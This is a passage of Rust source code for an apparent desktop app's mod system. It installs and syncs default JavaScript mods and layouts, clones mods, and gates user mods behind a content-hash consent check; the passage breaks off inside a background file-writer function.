//! Mods: folders of JavaScript under ~/.config/h0x-ade/mods that agents write and
//! HyperOx runs live (gpui-shell), plus the `h0x` module they import.

use crate::layout::Node;
use gpui::App;
use gpui_shell::{Capabilities, ExecuteGrant, HostError, HostModule, HostObject, HostValue, NetworkGrant};
use serde::Deserialize;
use serde_json::{Value, json};
use std::cell::{Cell, RefCell};
use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::rc::{Rc, Weak};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, SystemTime};

include!(concat!(env!("OUT_DIR"), "/default_mods.rs"));
include!(concat!(env!("OUT_DIR"), "/frame_mods.rs"));

#[cfg(test)]
mod render_tests;
#[cfg(test)]
mod click_tests_settings_a;
#[cfg(test)]
mod click_tests_settings_b;
#[cfg(test)]
mod click_tests_frame;
#[cfg(test)]
mod click_tests_panels;
#[cfg(test)]
mod lifecycle_tests;
#[cfg(test)]
mod conversation_tests;
#[cfg(test)]
mod inbox_tests;
#[cfg(test)]
mod text_tests;

/// The frame's own mods (welcome, ...): the app's, not the person's. Written
/// from the binary on every start, so no edit or broken mod can break them.
/// Loaded as `frame-<name>`.
pub fn frame_dir() -> PathBuf {
    app_dir().join("frame")
}

pub fn home() -> PathBuf {
    // HOME, or the profile folder on Windows.
    std::env::home_dir().unwrap_or_else(|| "/".into())
}

/// The fonts on this machine (`fonts()`): read when the window opens and
/// again when the home brings new ones.
static FONTS: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

pub fn note_fonts(cx: &gpui::App) {
    // Names starting with "." are the system's private UI fonts (macOS).
    let mut names: Vec<String> = cx.text_system().all_font_names().into_iter().filter(|n| !n.starts_with('.')).collect();
    names.sort_by_key(|n| n.to_lowercase());
    names.dedup();
    *FONTS.lock().unwrap() = names;
}

/// The app's home: `$H0X_ADE_HOME` (tests, experiments), else
/// `$XDG_CONFIG_HOME/h0x-ade`, else `~/.config/h0x-ade`, on every OS.
pub fn app_dir() -> PathBuf {
    let env = |k: &str| std::env::var_os(k).filter(|v| !v.is_empty()).map(PathBuf::from);
    env("H0X_ADE_HOME").unwrap_or_else(|| env("XDG_CONFIG_HOME").unwrap_or_else(|| home().join(".config")).join("h0x-ade"))
}

/// Where `h0x-core` reads its config.toml (mirrors the core's own lookup): a non-empty
/// `$XDG_CONFIG_HOME`, else `~/.config` (Windows: `%APPDATA%`, else `~\AppData\Roaming`).
pub fn core_config() -> PathBuf {
    core_config_in(|k| std::env::var_os(k).map(PathBuf::from), &home(), cfg!(windows))
}

fn core_config_in(env: impl Fn(&str) -> Option<PathBuf>, home: &Path, windows: bool) -> PathBuf {
    let env = |k: &str| env(k).filter(|v| !v.as_os_str().is_empty());
    let base = match env("XDG_CONFIG_HOME") {
        Some(xdg) => xdg,
        None if windows => env("APPDATA").unwrap_or_else(|| home.join("AppData").join("Roaming")),
        None => home.join(".config"),
    };
    base.join("h0x-core").join("config.toml")
}

/// Creates the app home. It holds settings, the control socket and mod
/// consent, so on unix it is kept private (0700) when this user owns it.
pub fn ensure_app_dir() -> std::io::Result<PathBuf> {
    let dir = app_dir();
    make_private_dir(&dir)?;
    Ok(dir)
}

fn make_private_dir(dir: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dir)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt, PermissionsExt};
        let meta = std::fs::metadata(dir)?;
        // SAFETY: getuid has no preconditions and cannot fail.
        if meta.uid() != unsafe { libc::getuid() } {
            tracing::warn!("{} belongs to another user; leaving its mode alone", dir.display());
        } else if meta.permissions().mode() & 0o777 != 0o700 {
            std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700))?;
        }
    }
    Ok(())
}

pub fn mods_dir() -> PathBuf {
    app_dir().join("mods")
}

const AGENTS_MD: &str = include_str!("../defaults/AGENTS.md");

/// Writes the agent guide and API types, and installs or updates the default
/// mods. Shipped mods are replaced whole; edits are first moved to a clone.
pub fn write_workspace() -> std::io::Result<()> {
    let dir = ensure_app_dir()?;
    std::fs::create_dir_all(mods_dir())?;
    write_if_changed(&dir.join("AGENTS.md"), AGENTS_MD)?;
    // Agents read AGENTS.md now; the pointer file we used to write goes (only ours).
    if std::fs::read_to_string(dir.join("CLAUDE.md")).is_ok_and(|s| s == "@AGENTS.md\n") {
        let _ = std::fs::remove_file(dir.join("CLAUDE.md"));
    }
    write_if_changed(&dir.join("h0x.d.ts"), DECLARATIONS)?;
    let types = gpui_shell::type_declarations(&gpui_shell::FrozenComponentRegistry::default());
    write_if_changed(&dir.join("gpui-kit.d.ts"), &types)?;
    let _ = std::fs::remove_dir_all(frame_dir());
    for (path, bytes) in FRAME_MODS {
        let file = frame_dir().join(path);
        std::fs::create_dir_all(file.parent().unwrap())?;
        std::fs::write(&file, bytes)?;
    }
    sync_defaults(&mods_dir(), &dir.join("installed.json"), DEFAULT_MODS)
}

static SYNC_NOTES: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

pub fn take_sync_notes() -> Vec<String> {
    std::mem::take(&mut *SYNC_NOTES.lock().unwrap())
}

fn edited_note(clone: &str) {
    SYNC_NOTES.lock().unwrap().push(clone.to_owned());
}

fn edited_name(parent: &Path, name: &str, suffix: &str) -> String {
    (1..).map(|i| if i == 1 { format!("{name}-edited") } else { format!("{name}-edited-{i}") })
        .find(|n| !parent.join(format!("{n}{suffix}")).exists()).unwrap()
}

fn sync_defaults(mods: &Path, installed_path: &Path, shipped_mods: &[(&str, &[u8])]) -> std::io::Result<()> {
    let read = match std::fs::read_to_string(installed_path) {
        Ok(text) => serde_json::from_str::<Installed>(&text).ok(),
        Err(e) => (e.kind() == std::io::ErrorKind::NotFound).then(Installed::new),
    };
    // Without a readable record an older mod and an edited one look the same.
    let damaged = read.is_none();
    let mut installed = read.unwrap_or_default();
    let aside = mods.with_file_name(format!("mods.before-{}", env!("CARGO_PKG_VERSION")));
    let mut kept = false;
    let names: std::collections::BTreeSet<&str> = shipped_mods.iter().filter_map(|(p, _)| p.split('/').next()).collect();
    let dropped: Vec<String> = installed.keys().filter(|n| !n.starts_with("layout:") && !names.contains(n.as_str())).cloned().collect();
    for name in dropped {
        let target = mods.join(&name);
        if installed.get(&name).is_some_and(|was| target.exists() && as_shipped(&target, was)) {
            std::fs::remove_dir_all(&target)?;
        }
        installed.remove(&name);
    }
    for name in names {
        let target = mods.join(name);
        let shipped: Files = shipped_mods.iter()
            .filter_map(|(p, bytes)| Some((p.strip_prefix(&format!("{name}/"))?.to_owned(), fingerprint(bytes))))
            .collect();
        if installed.get(name) == Some(&shipped) && target.exists() && as_shipped(&target, &shipped) {
            continue;
        }
        if target.exists() {
            if damaged && !as_shipped(&target, &shipped) {
                std::fs::create_dir_all(&aside)?;
                let free = (1..).map(|i| aside.join(if i == 1 { name.to_owned() } else { format!("{name}-{i}") })).find(|p| !p.exists()).unwrap();
                std::fs::rename(&target, free)?;
                kept = true;
            } else if !as_shipped(&target, installed.get(name).unwrap_or(&shipped)) {
                let clone = edited_name(mods, name, "");
                std::fs::rename(&target, mods.join(&clone))?;
                edited_note(&clone);
            } else {
                std::fs::remove_dir_all(&target)?;
            }
        }
        for (path, bytes) in shipped_mods.iter().filter(|(p, _)| p.starts_with(&format!("{name}/"))) {
            let file = mods.join(path);
            std::fs::create_dir_all(file.parent().unwrap())?;
            std::fs::write(&file, bytes)?;
        }
        installed.insert(name.to_owned(), shipped);
    }
    if kept {
        trouble("Mods installed again", format!("The record of installed mods was damaged. Your earlier copies are in {}.", aside.display()));
    }
    write_if_changed(installed_path, serde_json::to_string_pretty(&installed).unwrap() + "\n")
}

pub fn sync_layouts(home: &Path, layouts: &[(&str, &str)]) -> std::io::Result<()> {
    let record = home.join("installed.json");
    let mut installed: Installed = serde_json::from_str(&std::fs::read_to_string(&record).unwrap_or_default()).unwrap_or_default();
    let dir = home.join("layouts");
    std::fs::create_dir_all(&dir)?;
    if dir.join(".base").exists() {
        std::fs::remove_dir_all(dir.join(".base"))?;
    }
    let dropped: Vec<String> = installed.keys().filter(|k| k.strip_prefix("layout:").is_some_and(|n| !layouts.iter().any(|(name, _)| *name == n))).cloned().collect();
    for key in dropped {
        let path = dir.join(format!("{}.json", &key["layout:".len()..]));
        if path.exists() && installed[&key].get("json").is_some_and(|hash| std::fs::read_to_string(&path).is_ok_and(|text| layout_fingerprint(&text) == *hash)) {
            std::fs::remove_file(path)?;
            let _ = std::fs::remove_file(dir.join(".state").join(format!("{}.json", &key["layout:".len()..])));
        }
        installed.remove(&key);
    }
    for (name, text) in layouts {
        let key = format!("layout:{name}");
        let hash = layout_fingerprint(text);
        let path = dir.join(format!("{name}.json"));
        if path.exists() {
            let current = layout_fingerprint(&std::fs::read_to_string(&path)?);
            let Some(was) = installed.get(&key).and_then(|f| f.get("json")) else {
                // From 0.1.x, which recorded no layouts: whether it was edited is
                // unknowable, so no rescue copy and no toast; kept aside, quietly.
                if current != hash {
                    std::fs::rename(&path, dir.join(format!("{name}.json.before-{}", env!("CARGO_PKG_VERSION"))))?;
                }
                std::fs::write(&path, text)?;
                installed.insert(key, [("json".into(), hash)].into());
                continue;
            };
            if current != *was && current != hash {
                let clone = edited_name(&dir, name, ".json");
                copy_layout_state(home, name, &clone)?;
                std::fs::rename(&path, dir.join(format!("{clone}.json")))?;
                edited_note(&clone);
            }
        }
        std::fs::write(&path, text)?;
        installed.insert(key, [("json".into(), hash)].into());
    }
    write_if_changed(&record, serde_json::to_string_pretty(&installed).unwrap() + "\n")
}

fn layout_fingerprint(text: &str) -> String {
    let canonical = serde_json::from_str::<Value>(text.trim_start_matches('\u{feff}')).ok().map(|mut v| {
        crate::layout_sync::normalize(&mut v);
        v.sort_all_objects();
        v.to_string()
    });
    fingerprint(canonical.as_deref().unwrap_or(text).as_bytes())
}

pub fn copy_layout_state(home: &Path, name: &str, to: &str) -> std::io::Result<()> {
    let dir = home.join("layouts/.state");
    match std::fs::copy(dir.join(format!("{name}.json")), dir.join(format!("{to}.json"))) {
        Ok(_) => Ok(()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound && !dir.join(format!("{name}.json")).exists() => {
            match std::fs::remove_file(dir.join(format!("{to}.json"))) {
                Ok(()) => Ok(()),
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(()),
                Err(e) => Err(e),
            }
        }
        Err(e) => Err(e),
    }
}

pub fn valid_name(name: &str) -> bool {
    !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

pub fn clone_mod(name: &str, to: &str) -> std::io::Result<()> {
    clone_mod_at(&mods_dir(), name, to)
}

fn clone_mod_at(mods: &Path, name: &str, to: &str) -> std::io::Result<()> {
    if !valid_name(name) || !valid_name(to) {
        return Err(std::io::Error::other("names use letters, digits, - or _"));
    }
    let source = mods.join(name);
    let target = mods.join(to);
    if !source.is_dir() {
        return Err(std::io::Error::other("no such mod"));
    }
    std::fs::create_dir(&target)?;
    fn copy(source: &Path, target: &Path, from: &str, to: &str) -> std::io::Result<()> {
        for entry in std::fs::read_dir(source)? {
            let entry = entry?;
            let dest = target.join(entry.file_name());
            if entry.file_type()?.is_dir() {
                std::fs::create_dir(&dest)?;
                copy(&entry.path(), &dest, from, to)?;
            } else {
                let bytes = std::fs::read(entry.path())?;
                std::fs::copy(entry.path(), &dest)?;
                if let Ok(text) = std::str::from_utf8(&bytes) {
                    let mut text = text.replace(&format!("mods/{from}/"), &format!("mods/{to}/"))
                        .replace(&format!("\"mods/{from}\""), &format!("\"mods/{to}\""))
                        .replace(&format!("'mods/{from}'"), &format!("'mods/{to}'"));
                    for key in ["mod", "\"mod\"", "'mod'"] {
                        for space in ["", " "] {
                            for quote in ["\"", "'"] {
                                text = text.replace(&format!("{key}:{space}{quote}{from}{quote}"), &format!("{key}:{space}{quote}{to}{quote}"));
                            }
                        }
                    }
                    std::fs::write(dest, text)?;
                }
            }
        }
        Ok(())
    }
    let result = (|| {
        copy(&source, &target, name, to)?;
        let path = target.join("mod.json");
        let mut meta: Value = if path.exists() { serde_json::from_str(&std::fs::read_to_string(&path)?)? } else { json!({}) };
        let Some(object) = meta.as_object_mut() else {
            return Err(std::io::Error::other("mod.json must be an object"));
        };
        object.insert("cloned_from".into(), json!({ "name": name, "version": env!("CARGO_PKG_VERSION") }));
        std::fs::write(path, serde_json::to_string_pretty(&meta)?)?;
        Ok(())
    })();
    if result.is_err() {
        let _ = std::fs::remove_dir_all(target);
    }
    result
}

/// Exactly as installed: every file unchanged and none added.
fn as_shipped(dir: &Path, files: &Files) -> bool {
    let (mut found, cut) = walk_mod(dir, true);
    found.retain(|f| f.rsplit('/').next() != Some(".DS_Store"));
    // gpui-shell writes these editor helpers when it loads a mod.
    found.retain(|f| !matches!(f.as_str(), "gpui-kit.d.ts" | "jsconfig.json") || files.contains_key(f));
    !cut && found.len() == files.len() && found.iter().all(|f| files.contains_key(f)) && untouched(dir, files)
}

/// File path (inside the mod) to content fingerprint.
type Files = std::collections::BTreeMap<String, String>;
/// Default mods HyperOx installed, with the files as installed.
type Installed = std::collections::BTreeMap<String, Files>;

/// FNV-1a: stable across builds, unlike std's hasher.
fn fingerprint(bytes: &[u8]) -> String {
    let h = bytes.iter().fold(0xcbf29ce484222325u64, |h, b| (h ^ *b as u64).wrapping_mul(0x100000001b3));
    format!("{h:016x}")
}

/// Whether every file HyperOx installed is still there as installed.
fn untouched(dir: &Path, files: &Files) -> bool {
    files.iter().all(|(path, want)| std::fs::read(dir.join(path)).is_ok_and(|b| fingerprint(&b) == *want))
}

fn write_if_changed(path: &Path, content: impl AsRef<[u8]>) -> std::io::Result<()> {
    let content = content.as_ref();
    if std::fs::read(path).ok().as_deref() != Some(content) {
        crate::persist::write_atomic(path, content)?;
    }
    Ok(())
}

/// Whether a mod may run (ADR-048): HyperOx's own mods do; any other runs once
/// the person allowed this exact code.
#[derive(Debug, PartialEq)]
pub enum Trust {
    Allowed,
    Denied,
    /// Not decided for this code (its hash) yet.
    Ask(String),
}

pub fn trust(found: &Found, choices: &BTreeMap<String, crate::settings::ModChoice>) -> Trust {
    let shipped = if found.dir.parent() == Some(frame_dir().as_path()) { FRAME_MODS } else { DEFAULT_MODS };
    if is_shipped(&found.dir, shipped) {
        return Trust::Allowed;
    }
    // Git dependencies are fetched at every load from outside the folder, so no answer covers them.
    if declares_dependencies(&found.dir) {
        return Trust::Denied;
    }
    // The hash leaves the generated editor helpers out, so a mod that runs one can't be answered for.
    if entry_is_helper(&found.dir) {
        return Trust::Denied;
    }
    if walk_mod(&found.dir, true).1 {
        eprintln!("mod {}: denied, it has more than {MAX_FILES} files or {} MiB (links included)", found.id, MAX_BYTES >> 20);
        return Trust::Denied;
    }
    decide(choices, &found.id, content_hash(&found.dir))
}

/// Whether `gpui-shell.json` declares any `dependencies` (a malformed value counts).
fn declares_dependencies(dir: &Path) -> bool {
    let Ok(text) = std::fs::read_to_string(dir.join("gpui-shell.json")) else { return false };
    match serde_json::from_str::<Value>(&text).ok().as_ref().and_then(|v| v.get("dependencies")) {
        None | Some(Value::Null) => false,
        Some(Value::Object(o)) => !o.is_empty(),
        Some(_) => true,
    }
}

/// The stored answer for this mod, if it was given for this code.
pub fn decide(choices: &BTreeMap<String, crate::settings::ModChoice>, id: &str, hash: String) -> Trust {
    match choices.get(id) {
        Some(c) if c.hash == hash && c.allow => Trust::Allowed,
        Some(c) if c.hash == hash => Trust::Denied,
        _ => Trust::Ask(hash),
    }
}

/// Byte for byte one of the mods HyperOx ships (by folder name), none added.
fn is_shipped(dir: &Path, shipped: &[(&str, &[u8])]) -> bool {
    let Some(name) = dir.file_name().and_then(|n| n.to_str()) else { return false };
    let prefix = format!("{name}/");
    let files: BTreeMap<&str, &[u8]> = shipped.iter().filter_map(|(p, bytes)| Some((p.strip_prefix(&prefix)?, *bytes))).collect();
    if files.is_empty() {
        return false;
    }
    let mut found = mod_files(dir, true);
    // Finder writes these on a Mac; they are no part of a mod.
    found.retain(|f| f.rsplit('/').next() != Some(".DS_Store"));
    // gpui-shell writes these editor helpers when it loads a mod.
    found.retain(|f| !matches!(f.as_str(), "gpui-kit.d.ts" | "jsconfig.json") || files.contains_key(f.as_str()));
    found.len() == files.len() && found.iter().all(|f| files.get(f.as_str()).is_some_and(|want| std::fs::read(dir.join(f)).is_ok_and(|b| b == *want)))
}

/// SHA-256 over every file of a mod (names and bytes), dot files included:
/// the code a person's answer is for. The generated editor helpers don't count.
pub fn content_hash(dir: &Path) -> String {
    let mut all = Vec::new();
    // gpui-shell rewrites gpui-kit.d.ts and writes a jsconfig.json once; a jsconfig.json
    // that is not JSON can't be an editor config (the loader refuses to import it, but it is hashed anyway).
    let helper_config = std::fs::read(dir.join("jsconfig.json")).is_ok_and(|b| serde_json::from_slice::<Value>(&b).is_ok());
    for f in mod_files(dir, true).into_iter().filter(|f| f != "gpui-kit.d.ts" && !(helper_config && f == "jsconfig.json")) {
        let bytes = std::fs::read(dir.join(&f)).unwrap_or_default();
        all.extend_from_slice(format!("{f}\0{}\0", bytes.len()).as_bytes());
        all.extend_from_slice(&bytes);
    }
    crate::update::sha256(&all)
}

/// What the consent walk reads at most: a link to a drive root must not hang it.
const MAX_FILES: usize = 20_000;
const MAX_BYTES: u64 = 512 * 1024 * 1024;

/// A mod's files, `/`-separated and sorted (dot files only when asked). Folder
/// links are followed (a mod may link its fonts elsewhere), each real folder once.
fn mod_files(root: &Path, dots: bool) -> Vec<String> {
    walk_mod(root, dots).0
}

/// `mod_files`, and whether the walk stopped at `MAX_FILES` or `MAX_BYTES`.
fn walk_mod(root: &Path, dots: bool) -> (Vec<String>, bool) {
    let mut out = Vec::new();
    let mut bytes = 0u64;
    let mut seen = std::collections::HashSet::new();
    let mut pending = vec![root.to_path_buf()];
    while let Some(dir) = pending.pop() {
        if !seen.insert(std::fs::canonicalize(&dir).unwrap_or_else(|_| dir.clone())) {
            continue;
        }
        for e in std::fs::read_dir(&dir).into_iter().flatten().flatten() {
            if !dots && e.file_name().to_string_lossy().starts_with('.') {
                continue;
            }
            let path = e.path();
            if path.is_dir() {
                pending.push(path);
            } else if let Ok(rel) = path.strip_prefix(root) {
                // A name that is not text still counts: it was added.
                let rel = rel.to_string_lossy();
                bytes += std::fs::metadata(&path).map(|m| m.len()).unwrap_or(0);
                if out.len() >= MAX_FILES || bytes > MAX_BYTES {
                    out.sort();
                    return (out, true);
                }
                out.push(rel.replace('\\', "/"));
            }
        }
    }
    out.sort();
    (out, false)
}

/// Whether the manifest's `entry` is one of the editor helpers, which the
/// consent hash leaves out because gpui-shell rewrites them on every load.
fn entry_is_helper(dir: &Path) -> bool {
    let Ok(text) = std::fs::read_to_string(dir.join("gpui-shell.json")) else { return false };
    let Some(entry) = serde_json::from_str::<Value>(&text).ok().and_then(|v| v.get("entry")?.as_str().map(str::to_owned)) else { return false };
    let mut parts: Vec<&str> = Vec::new();
    for part in entry.split(['/', '\\']) {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            p => parts.push(p),
        }
    }
    parts.len() == 1 && (parts[0].eq_ignore_ascii_case("jsconfig.json") || parts[0].eq_ignore_ascii_case("gpui-kit.d.ts"))
}

/// Mods asked about this run (id and hash): one prompt each.
static ASKED: std::sync::Mutex<Vec<(String, String)>> = std::sync::Mutex::new(Vec::new());

/// Asks the person once whether this mod may run (the frame's consent dialog).
pub fn ask(found: &Found, hash: String) {
    // The dialog itself, edited, can only be allowed in settings.json.
    if found.id == "frame-consent" {
        return;
    }
    let key = (found.id.clone(), hash.clone());
    {
        let mut asked = ASKED.lock().unwrap();
        if asked.contains(&key) {
            return;
        }
        asked.push(key);
    }
    let props = json!({ "id": found.id, "folder": found.dir.to_string_lossy(), "hash": hash });
    request(Request::OpenOverlay { id: new_overlay_id(), spec: json!({ "mod": "frame-consent", "kind": "dialog", "width": 440, "height": 230, "props": props }) });
}

/// Where a mod would like to go the first time it appears (mod.json).
#[derive(Deserialize, Default, Clone)]
pub struct Hint {
    #[serde(default)]
    pub place: Option<String>,
    #[serde(default)]
    pub size: Option<f32>,
    /// `pane.go` can give it the keyboard.
    #[serde(default)]
    pub focusable: bool,
}

#[derive(Clone)]
pub struct Found {
    pub id: String,
    pub dir: PathBuf,
    pub hint: Hint,
    pub stamp: SystemTime,
}

/// Every mod folder that has a main.js.
pub fn scan() -> Vec<Found> {
    let mut found = scan_dir(&mods_dir(), "");
    found.extend(scan_dir(&frame_dir(), "frame-"));
    found.sort_by(|a, b| a.id.cmp(&b.id));
    found
}

fn scan_dir(root: &Path, prefix: &str) -> Vec<Found> {
    let Ok(entries) = std::fs::read_dir(root) else { return Vec::new() };
    entries
        .flatten()
        .filter(|e| e.path().join("main.js").is_file())
        .filter_map(|e| {
            let id = format!("{prefix}{}", e.file_name().to_str()?);
            // `frame-` ids are the app's own pages, trusted with frame-only functions: never a person's mod.
            if id.starts_with('.') || (prefix.is_empty() && id.starts_with("frame-")) {
                return None;
            }
            let dir = e.path();
            let hint = std::fs::read_to_string(dir.join("mod.json")).ok().and_then(|s| serde_json::from_str(&s).ok()).unwrap_or_default();
            let stamp = std::fs::read_dir(&dir)
                .into_iter()
                .flatten()
                .flatten()
                .filter_map(|f| f.metadata().ok()?.modified().ok())
                .max()
                .unwrap_or(SystemTime::UNIX_EPOCH);
            Some(Found { id, dir, hint, stamp })
        })
        .collect()
}

/// What mods ask of the window.
pub enum Request {
    Run { name: String, args: Value },
    OpenOverlay { id: String, spec: Value },
    CloseOverlay { id: String },
    Refresh,
    /// From `h0x-ade do` / `h0x-ade status` (control.rs); answer on `reply`.
    Control { cmd: Value, reply: std::sync::mpsc::Sender<Value> },
}

static REQUESTS: OnceLock<async_channel::Sender<Request>> = OnceLock::new();

thread_local! {
    static FINAL_KILLS: RefCell<Option<(std::sync::Arc<crate::core_link::Core>, std::time::Instant)>> = const { RefCell::new(None) };
}

/// The event loop stops before queued commands run at quit. Send final terminal
/// kills to the core now, bounded by the same deadline as the mod's cleanup.
pub fn final_cleanup(core: std::sync::Arc<crate::core_link::Core>, deadline: std::time::Instant, body: impl FnOnce()) {
    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) { FINAL_KILLS.with_borrow_mut(|slot| { slot.take(); }); }
    }
    FINAL_KILLS.with_borrow_mut(|slot| {
        assert!(slot.is_none(), "nested final cleanup");
        *slot = Some((core, deadline));
    });
    let _reset = Reset;
    body();
}

/// The folders of the spaces open on this computer (`spaces()`; remote
/// spaces' folders are on their machine). Read on the window thread.
pub fn local_space_folders() -> Vec<PathBuf> {
    SNAPSHOT.with(|s| {
        s.borrow().spaces.as_array().into_iter().flatten()
            .filter(|p| p.get("machine").and_then(Value::as_str).is_none_or(str::is_empty))
            .filter_map(|p| p.get("folder")?.as_str().map(PathBuf::from))
            .filter(|f| f.is_absolute() && !crate::links::elsewhere(f))
            .collect()
    })
}

/// The live folders of the terminals open on this computer (`panes()`, plus
/// the `focused()` terminal, which a floating block terminal or a shown agent
/// makes a non-pane): the Files panel lists the focused terminal's folder,
/// which can differ from its space's. Read on the window thread.
pub fn local_pane_folders() -> Vec<PathBuf> {
    SNAPSHOT.with(|s| {
        let s = s.borrow();
        s.panes.as_array().into_iter().flatten().chain(std::iter::once(&s.focused))
            .filter(|p| p.get("terminal").and_then(Value::as_str).is_some_and(|t| !t.is_empty() && !t.contains('/')))
            // A shown agent's folder is on the agent's machine, not the pane's.
            .filter(|p| p.get("cwd_of").and_then(Value::as_str).is_none_or(|a| !a.contains('/')))
            .filter_map(|p| p.get("cwd")?.as_str().map(PathBuf::from))
            .filter(|f| f.is_absolute() && !crate::links::elsewhere(f))
            .collect()
    })
}

/// Navigation order set by the mod that lists agents, with stale entries removed and new agents appended.
pub fn agent_order(available: Vec<String>) -> Vec<String> {
    AGENT_ORDER.with(|s| {
        let mut order = Vec::new();
        for addr in s.borrow().iter().chain(available.iter()) {
            if available.contains(addr) && !order.contains(addr) {
                order.push(addr.clone());
            }
        }
        order
    })
}

pub fn shared(key: &str) -> Option<Value> {
    with_shared(|s| s.values.get(key).cloned())
}

/// Sets a value every mod can read (persisted in shared.json); mods re-render.
pub fn set_shared(key: String, value: Value) {
    if key == "frame.welcomed" {
        crate::update::welcomed();
    }
    crate::phone::written(&key);
    if with_shared(|s| s.set(key, value)) {
        request(Request::Refresh);
    }
}

fn with_shared<R>(f: impl FnOnce(&mut SharedStore) -> R) -> R {
    SHARED.with_borrow_mut(|slot| f(slot.get_or_insert_with(|| SharedStore::load(app_dir().join("shared.json")))))
}

/// Called after mod close handlers, so their last changes reach disk before exit.
pub fn finish_shared() {
    SHARED.with_borrow_mut(|slot| {
        if let Some(store) = slot {
            store.finish();
        }
    });
}

/// Error toasts (title, text) the window has not shown yet.
type Troubles = Arc<Mutex<Vec<(String, String)>>>;

static TROUBLES: Mutex<Vec<(String, String)>> = Mutex::new(Vec::new());

/// An error to tell from where there is no window at hand.
pub fn trouble(title: &str, text: String) {
    TROUBLES.lock().unwrap_or_else(std::sync::PoisonError::into_inner).push((title.to_owned(), text));
}

/// The errors to show now, each once.
pub fn take_troubles() -> Vec<(String, String)> {
    let mut all = std::mem::take(&mut *TROUBLES.lock().unwrap_or_else(std::sync::PoisonError::into_inner));
    all.append(&mut with_shared(|s| std::mem::take(&mut *s.troubles.lock().unwrap_or_else(std::sync::PoisonError::into_inner))));
    all
}

type SavedReply = async_channel::Sender<Result<(), String>>;

enum SharedWrite {
    Text(String),
    /// Answered once all the texts before it are written, or the write failed.
    Saved(SavedReply),
}

struct SharedStore {
    values: serde_json::Map<String, Value>,
    path: PathBuf,
    writable: bool,
    writer: Option<(std::sync::mpsc::Sender<SharedWrite>, std::thread::JoinHandle<()>)>,
    troubles: Troubles,
}

impl SharedStore {
    fn load(path: PathBuf) -> Self {
        let mut writable = true;
        let mut troubles = Vec::new();
        let unsaved = "Saved workspaces, session names, pins and panel choices start empty, and new ones are lost when Hyper-0x closes.";
        let values = match std::fs::read(&path) {
            Ok(bytes) => match serde_json::from_slice(&bytes) {
                Ok(values) => values,
                Err(error) => {
                    let backup = crate::window::aside(&path, "corrupt");
                    match std::fs::rename(&path, &backup) {
                        Ok(()) => {
                            tracing::warn!("{} is invalid ({error}); kept in {}", path.display(), backup.display());
                            troubles.push(("shared.json was damaged".into(), format!("It was put aside as {}. Saved workspaces, session names, pins and panel choices start empty. To get them back: close Hyper-0x, correct that file ({error}) and name it shared.json again.", backup.display())));
                        }
                        Err(e) => {
                            writable = false;
                            troubles.push(("shared.json is damaged".into(), format!("{}: {error}. {unsaved} Close Hyper-0x, correct or move that file, then start it again.", path.display())));
                            tracing::warn!("{} is invalid ({error}); cannot keep it aside: {e}; shared persistence disabled", path.display());
                        }
                    }
                    serde_json::Map::new()
                }
            },
            Err(error) => {
                if error.kind() != std::io::ErrorKind::NotFound {
                    writable = false;
                    tracing::warn!("cannot read {}: {error}; shared persistence disabled", path.display());
                    troubles.push(("shared.json can't be read".into(), format!("{}: {error}. {unsaved} Close Hyper-0x and any program that uses that file, then start it again.", path.display())));
                }
                serde_json::Map::new()
            }
        };
        Self { values, path, writable, writer: None, troubles: Arc::new(Mutex::new(troubles)) }
    }

    fn set(&mut self, key: String, value: Value) -> bool {
        if self.values.get(&key) == Some(&value) {
            return false;
        }
        self.values.insert(key, value);
        if self.writable {
            let (writer, _) = self.writer.get_or_insert_with(|| shared_writer(self.path.clone(), self.troubles.clone()));
            if let Err(error) = writer.send(SharedWrite::Text(serde_json::to_string(&self.values).expect("shared values encode as JSON"))) {
                tracing::warn!("shared writer stopped: {error}");
            }
        }
        true
    }

    /// Answers when everything set so far is on the disk, or why it isn't.
    fn saved(&self) -> async_channel::Receiver<Result<(), String>> {
        let (tx, rx) = async_channel::bounded(1);
        if !self.writable {
            let _ = tx.try_send(Err(format!("{} can't be used, so it is lost when Hyper-0x closes. Correct or move that file, then start Hyper-0x again.", self.path.display())));
        } else if let Some((writer, _)) = &self.writer {
            let _ = writer.send(SharedWrite::Saved(tx));
        } else {
            let _ = tx.try_send(Ok(()));
        }
        rx
    }

    fn finish(&mut self) {
        if let Some((sender, worker)) = self.writer.take() {
            drop(sender);
            if worker.join().is_err() {
                tracing::warn!("shared writer stopped before saving finished");
            }
        }
    }
}

fn shared_writer(path: PathBuf, troubles: Troubles) -> (std::sync::mpsc::Sender<SharedWrite>, std::thread::JoinHandle<()>) {
    use std::sync::mpsc::RecvTimeoutError;
    let (tx, rx) = std::sync::mpsc::channel::<SharedWrite>();
    let worker = std::thread::spawn(move || {
        // The newest text that is not on the disk yet.
        let mut unsaved: Option<String> = None;
        let mut failing = false;
        loop {
            let first = match unsaved {
                Some(_) => rx.recv_timeout(Duration::from_secs(5)),
                None => rx.recv().map_err(|_| RecvTimeoutError::Disconnected),
            };
            let closing = matches!(first, Err(RecvTimeoutError::Disconnected));
            let mut waiting = Vec::new();
            // A burst needs only its newest snapshot. Never let an older write land last.
            for next in first.into_iter().chain(rx.try_iter()) {
                match next {
                    SharedWrite::Text(text) => unsaved = Some(text),
                    SharedWrite::Saved(reply) => waiting.push(reply),
                }
            }
            let mut result = Ok(());
            if let Some(text) = &unsaved {
                // A scanner may hold the file for a moment.
                let written = crate::persist::write_atomic(&path, text).or_else(|_| {
                    std::thread::sleep(Duration::from_millis(200));
                    crate::persist::write_atomic(&path, text)
                });
                match written {
                    Ok(()) => (unsaved, failing) = (None, false),
                    Err(error) => {
                        tracing::warn!("cannot write {}: {error}", path.display());
                        let why = format!("{}: {error}. It stays while Hyper-0x is open and is saved as soon as that works. Free some disk space or check that folder.", path.display());
                        if !std::mem::replace(&mut failing, true) {
